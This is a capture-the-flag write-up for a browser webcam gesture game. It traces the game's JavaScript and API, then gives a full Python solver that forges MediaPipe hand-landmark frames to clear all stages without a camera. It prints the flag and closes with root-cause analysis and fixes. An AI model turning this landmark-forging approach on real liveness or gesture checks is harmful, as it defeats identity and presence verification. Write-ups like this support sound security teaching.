# The Last Retry

**Challenge:** The Last Retry  
**URL:** https://lastretry.isdf.tech  
**Category:** Miscellaneous / Web  
**Flag:** `BYPASS_CTF{e2621e83763cad62ce2ae36f6c51}`  
**Event:** BYPASS CTF

---

## Overview

The Last Retry is a browser gesture game: clear 24 hand-gesture stages within 88 seconds. A wrong gesture resets the run. The page asks for webcam permission and uses MediaPipe HandLandmarker to turn camera frames into hand landmarks.

The webcam is not a security boundary. The browser only sends pose geometry to the server. The server does not receive video, images, or any attestation that a real camera produced the samples. By inspecting the JavaScript modules and replaying the API with synthetic MediaPipe landmarks, the run can be completed without a webcam.

The challenge consists of three frontend modules:

- `/main.js?v=8` — game state, camera capture, API calls, countdown, submit logic.
- `/gestures.js?v=8` — gesture definitions, landmark feature extraction, geometry-only hand recognition.
- `/tracking.js?v=8` — rolling evidence gate (`GestureGate`) that decides when to submit frames.

---

## Recon

### 1. Inspect the page source

The page loads:

```html
<script type="module" src="/main.js?v=8"></script>
```

`main.js` imports gesture detection and tracking code:

```javascript
import {GESTURES,features,recognizeDetailed,recognizeHand,labelFromState,fingerStates,isHandGesture,isDual,ruleFor,SINGLE_HARD,DUAL_EASY,DUAL_HARD} from './gestures.js?v=8';
import {GestureGate,recoveryCredit,RUN_GRACE_MS} from './tracking.js?v=8';
```

The available gestures are defined in `gestures.js`. They include single-hand poses such as `palm`, `fist`, `peace`, `point`, `thumbs`, `pinch_index`, `pinch_middle_open`, and dual-hand pairs such as `dual_1` through `dual_16`.

### 2. Inspect the API flow

The client API helper is:

```javascript
async function api(data){
  const options=data?{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)}:{method:'GET'};
  const r=await fetch('/api/run',{...options,cache:'no-store',signal:AbortSignal.timeout(9000)});
  if(!r.ok)throw Error('Screening service unavailable (HTTP '+r.status+')');
  return r.json();
}
```

First, `GET /api/run` checks readiness:

```bash
curl -sS https://lastretry.isdf.tech/api/run
```

Response:

```json
{"ok":true,"version":8,"status":"ready","stages":24}
```

Then `begin()` requests a run:

```javascript
const data = await api({action:'start'});
```

`POST /api/run` with `{"action":"start"}` returns the run token and the first target:

```json
{
  "ok": true,
  "token": "...",
  "step": 1,
  "total": 24,
  "round": 1,
  "boss": false,
  "bossStep": null,
  "mode": "copy",
  "art": "pinch_middle",
  "target": "pinch_middle",
  "deadline": 1798354029285,
  "globalDeadline": 1798354113385,
  "serverNow": 1798354025385,
  "graceLeft": 6000
}
```

Important fields:

| Field | Meaning |
|---|---|
| `token` | Per-stage run token passed back on the next answer |
| `target` | Exact gesture ID the server expects |
| `art` | Prompt image gesture ID; differs from `target` in reverse mode |
| `deadline` | Per-stage deadline (`serverNow + ~3.9s`) |
| `globalDeadline` | Run deadline (`serverNow + 88s`) |
| `step` / `round` | Current stage, 1 through 24 |
| `boss` / `bossStep` | Memory-chain stage metadata |

Every successful answer returns a new `token`, the next `target`, and the next deadlines. The server therefore reveals every expected gesture directly. The client-side prompt image does not need to be interpreted.

### 3. Identify the submitted sample format

Each recognition frame is produced by `features()` in `gestures.js`:

```javascript
const hr = handModel[handMethod](v, t);
const hands = hr.landmarks || [];
const f = features(null, hands, v.videoWidth / Math.max(1, v.videoHeight), hr.worldLandmarks || [], []);
const states = (f.hands || []).map((h, i) => fingerStates(h, f.world?.[i]));
const detail = recognizeDetailed(f, target, states);
```

`features()` outputs:

```javascript
{
  pose: null,
  hands: [[[x,y,z], ... 21 landmarks], ...],
  world: [[[x,y,z], ... 21 landmarks], ...],
  hints: [null, ...],
  positions: [0.5], // or [left, right] for two hands
  quality: [1]
}
```

For each detected hand, MediaPipe returns 21 landmarks:

| Indices | Part |
|---|---|
| `0` | Wrist |
| `1-4` | Thumb (CMC, MCP, IP, tip) |
| `5-8` | Index (MCP, PIP, DIP, tip) |
| `9-12` | Middle |
| `13-16` | Ring |
| `17-20` | Pinky |

`features()` normalizes each hand relative to the wrist and divides by the wrist-to-middle-MCP distance:

```javascript
const normalizeHand=(p,minScale)=>{const s=d3(p[0],p[9]);if(s<minScale)return null;const out=p.map(v=>v.map((x,i)=>rounded((x-p[0][i])/s)));return out.every(v=>sane(v,3))?out:null;};
```

The final submission sends the last six accepted frames:

```javascript
const data = await api({
  action: 'answer',
  token: current.token,
  samples: input.slice(-6),
  recoveryMs
});
```

The server validates those six feature frames. It has no source image or video. Therefore any JSON frames whose normalized landmarks satisfy the target gesture geometry are accepted.

Empty samples are rejected with `HOLD POSE A LITTLE LONGER`, confirming the server checks the submitted geometry.

### 4. Understand the gesture geometry checks

`gestures.js` performs geometry-only checks with `scanHand()` and `matchHand()`:

- Finger extension uses reach ratio, PIP/DIP bend cosines, radial distance, and outward reach.
- A pinch uses the fused 2D/3D distance between thumb tip (`4`) and fingertip (`8`, `12`, `16`, or `20`).
- A pinch must be `deliberate`; a fingertip buried in the palm is not accepted.
- A fist is detected separately as a compact hand with no deliberate pinch and no clear outward thumb.
- Dual gestures run two independent hand states and match each hand against the pair rules.

This means a synthetic hand can be built deterministically from 21 normalized 3D points for each gesture.

---

## Exploitation

### Synthetic landmark model

The solver uses a canonical normalized hand:

- Wrist at `[0, 0, 0]`.
- Middle MCP at `[0, 0.98, 0]`.
- Index, ring, and pinky MCP knuckles spread across the palm.
- Extended finger: straight segments along the wrist-to-knuckle ray.
- Curled finger: segments folded back toward the knuckle.
- Extended thumb: points outward sideways from the palm.
- Tucked thumb: folded near the palm.
- Pinch gesture: the target fingertip is placed below its knuckle so the contact is deliberate, and the thumb tip is routed to that same point.
- Dual gesture: two synthetic hands are supplied in the pair order, with separated `positions` values `[0.2, 0.8]`.

### Submit loop

1. `POST /api/run {"action":"start"}`.
2. Read `target` from the response.
3. Build a synthetic feature frame for that target.
4. Send six identical copies in `samples`.
5. Read the next `target` from the response.
6. Repeat until `won: true`.

The original solve completed all 24 stages in **14882 ms** (limited by network round trips, well inside the 88-second global deadline).

### Python solver

The standalone solver below uses only the Python standard library. Save the fenced block as `solver.py` and run it with:

```bash
python3 solver.py
```

```python
#!/usr/bin/env python3
"""Solver for BYPASS CTF 'The Last Retry'.

Forges MediaPipe hand-feature frames for each gesture target returned by the
server and submits six identical frames per answer.
"""
import json
import sys
import urllib.request

BASE = "https://lastretry.isdf.tech/api/run"
HEADERS = {
    "Content-Type": "application/json",
    "User-Agent": (
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0 Safari/537.36"
    ),
}

# MediaPipe hand landmark roots: index, middle, ring, pinky MCP joints.
ROOTS = [5, 9, 13, 17]
FINGER_NAMES = ["index", "middle", "ring", "pinky"]
BASE_KNUCKLES = {
    5: (-0.32, 0.82, 0.02),
    9: (0.00, 0.98, 0.00),
    13: (0.28, 0.90, 0.02),
    17: (0.50, 0.78, 0.04),
}

# gesture id -> (extended flags for index/middle/ring/pinky, thumb extended, pinch finger)
SINGLE_GESTURES = {
    "palm": ([1, 1, 1, 1], 1, None),
    "fist": ([0, 0, 0, 0], 0, None),
    "thumbs": ([0, 0, 0, 0], 1, None),
    "shaka": ([0, 0, 0, 1], 1, None),
    "peace": ([1, 1, 0, 0], 0, None),
    "point": ([1, 0, 0, 0], 0, None),
    "rock": ([1, 0, 0, 1], 0, None),
    "okay": ([0, 1, 1, 1], 1, "index"),
    "pinch": ([1, 1, 1, 1], 1, "index"),
    "inner_two": ([0, 1, 1, 0], 0, None),
    "ring_pinky": ([0, 0, 1, 1], 0, None),
    "three": ([1, 1, 1, 0], 0, None),
    "pinky_only": ([0, 0, 0, 1], 0, None),
    "middle_only": ([0, 1, 0, 0], 0, None),
    "outer_two": ([1, 0, 0, 1], 0, None),
    "index_ring": ([1, 0, 1, 0], 0, None),
    "pinch_index": ([0, 1, 1, 1], 1, "index"),
    "pinch_middle": ([1, 0, 1, 1], 1, "middle"),
    "pinch_ring": ([1, 1, 0, 1], 1, "ring"),
    "pinch_pinky": ([1, 1, 1, 0], 1, "pinky"),
    "pinch_middle_open": ([1, 0, 0, 1], 1, "middle"),
    "pinch_ring_open": ([1, 1, 0, 1], 1, "ring"),
}

# Pair order follows GESTURES in gestures.js: (left/A hand, right/B hand).
PAIRS = {
    "dual_1": ("pinch_index", "pinch_middle"),
    "dual_2": ("pinch_ring", "pinch_pinky"),
    "dual_3": ("palm", "inner_two"),
    "dual_4": ("pinch_pinky", "three"),
    "dual_5": ("pinch_middle", "shaka"),
    "dual_6": ("pinch_ring", "outer_two"),
    "dual_7": ("middle_only", "pinch_index"),
    "dual_8": ("pinch_pinky", "ring_pinky"),
    "dual_9": ("pinch_middle_open", "pinch_ring"),
    "dual_10": ("pinch_ring_open", "pinch_pinky"),
    "dual_11": ("pinky_only", "three"),
    "dual_12": ("inner_two", "shaka"),
    "dual_13": ("pinch_ring", "pinch_middle"),
    "dual_14": ("pinch_pinky", "pinch_index"),
    "dual_15": ("three", "pinch_middle_open"),
    "dual_16": ("outer_two", "pinch_ring_open"),
}


def add(a, b, scale=1.0):
    return [
        a[0] + b[0] * scale,
        a[1] + b[1] * scale,
        (a[2] if len(a) > 2 else 0.0) + (b[2] if len(b) > 2 else 0.0) * scale,
    ]


def unit(v):
    length = (v[0] ** 2 + v[1] ** 2 + v[2] ** 2) ** 0.5
    return [v[0] / length, v[1] / length, v[2] / length]


def make_hand(ext, thumb, pinch=None):
    hand = [None] * 21
    hand[0] = [0.0, 0.0, 0.0]
    for joint in ROOTS:
        hand[joint] = list(BASE_KNUCKLES[joint])

    for i, root in enumerate(ROOTS):
        name = FINGER_NAMES[i]
        if pinch == name:
            continue
        knuckle = BASE_KNUCKLES[root]
        direction = unit(knuckle)
        if ext[i]:
            lengths = (0.32, 0.24, 0.18)
            hand[root + 1] = add(knuckle, direction, lengths[0])
            hand[root + 2] = add(knuckle, direction, lengths[0] + lengths[1])
            hand[root + 3] = add(
                knuckle, direction, lengths[0] + lengths[1] + lengths[2]
            )
        else:
            hand[root + 1] = add(knuckle, direction, 0.26)
            hand[root + 2] = add(knuckle, direction, 0.03)
            hand[root + 3] = add(knuckle, direction, -0.05)

    if thumb:
        hand[1] = [-0.15, 0.10, 0.05]
        hand[2] = [-0.35, 0.30, 0.08]
        hand[3] = [-0.52, 0.55, 0.10]
        hand[4] = [-0.72, 0.55, 0.12]
    else:
        hand[1] = [-0.12, 0.12, 0.04]
        hand[2] = [-0.35, 0.28, 0.06]
        hand[3] = [-0.52, 0.34, 0.07]
        hand[4] = [-0.22, 0.60, 0.08]

    if pinch:
        idx = FINGER_NAMES.index(pinch)
        root = ROOTS[idx]
        knuckle = BASE_KNUCKLES[root]
        # Put pinched fingertip lower than its knuckle so the contact counts as
        # deliberate, then route the thumb tip to the same point.
        tip = [
            knuckle[0] + (-0.08 if knuckle[0] < 0 else 0.06),
            knuckle[1] + 0.34,
            0.06,
        ]
        hand[root + 1] = [knuckle[0], knuckle[1] + 0.14, 0.04]
        hand[root + 2] = [
            (knuckle[0] + tip[0]) / 2.0,
            knuckle[1] + 0.27,
            0.05,
        ]
        hand[root + 3] = tip[:]
        hand[2] = [-0.30, 0.35, 0.06]
        hand[3] = [
            (hand[2][0] + tip[0]) / 2.0,
            (hand[2][1] + tip[1]) / 2.0 - 0.12,
            0.07,
        ]
        hand[4] = tip[:]

    return hand


def hand_for_single(gesture):
    ext, thumb, pinch = SINGLE_GESTURES[gesture]
    return make_hand(ext, thumb, pinch)


def sample_for(target):
    if target in PAIRS:
        left, right = PAIRS[target]
        hands = [hand_for_single(left), hand_for_single(right)]
        positions = [0.2, 0.8]
        quality = [1.0, 1.0]
    else:
        hands = [hand_for_single(target)]
        positions = [0.5]
        quality = [1.0]

    return {
        "pose": None,
        "hands": hands,
        "world": [[point[:] for point in hand] for hand in hands],
        "hints": [None for _ in hands],
        "positions": positions,
        "quality": quality,
    }


def api(payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    request = urllib.request.Request(BASE, data=data, headers=HEADERS)
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            return json.loads(response.read().decode())
    except urllib.error.HTTPError as exc:
        body = exc.read().decode(errors="replace")
        raise SystemExit(f"HTTP {exc.code}: {body}") from exc


def main():
    state = api({"action": "start"})
    if not state.get("ok"):
        raise SystemExit(f"start failed: {state}")

    print(
        f"start target={state['target']} round={state['round']}/{state['total']} "
        f"mode={state.get('mode')} boss={state.get('boss')}"
    )

    for _ in range(64):
        sample = sample_for(state["target"])
        answer = api(
            {
                "action": "answer",
                "token": state["token"],
                "samples": [sample] * 6,
                "recoveryMs": 0,
            }
        )

        if answer.get("retry"):
            print(f"retry: {answer.get('reason')}")
            continue
        if not answer.get("ok"):
            raise SystemExit(f"failed: {answer.get('reason')}")

        print(
            f"step {state['step']:02d} {state['target']} -> ok "
            f"next={answer.get('target', '-')} won={bool(answer.get('won'))}"
        )

        if answer.get("won"):
            print(f"FLAG: {answer['flag']}")
            print(f"elapsed_ms: {answer.get('elapsed')}")
            return

        state = answer

    raise SystemExit("run did not finish within 64 answers")


if __name__ == "__main__":
    sys.exit(main())
```

---

## Result

The 24-stage run completed successfully and returned:

```text
FLAG: BYPASS_CTF{e2621e83763cad62ce2ae36f6c51}
elapsed_ms: 22220
```

(An earlier run with the same synthetic-frame strategy returned the same flag in `14882 ms`.)

---

## Root Cause

The server relies on client-submitted pose geometry as proof of a real webcam gesture. Because the client controls the submitted landmark coordinates, an attacker can generate valid MediaPipe-style hand landmarks directly and satisfy the geometry checks without using a camera or performing any gesture.

There is no camera attestation, liveness challenge, server-side image validation, signed frame data, or behavioral timing evidence that ties the samples to a real sensor.

---

## Fix Recommendations

1. Do not trust client-normalized landmarks as proof of camera input.
2. Require server-side validation of signed or encrypted frames generated by a trusted component.
3. If webcam liveness matters, use a challenge-response protocol with server-issued nonces, freshness checks, and sensor attestation.
4. Add rate-limit and anomaly detection for repeated identical frames and impossible pose sequences.
5. Treat `target` and all game state as untrusted client data unless protected by server-side session integrity.

---

## Flag

```text
BYPASS_CTF{e2621e83763cad62ce2ae36f6c51}
```
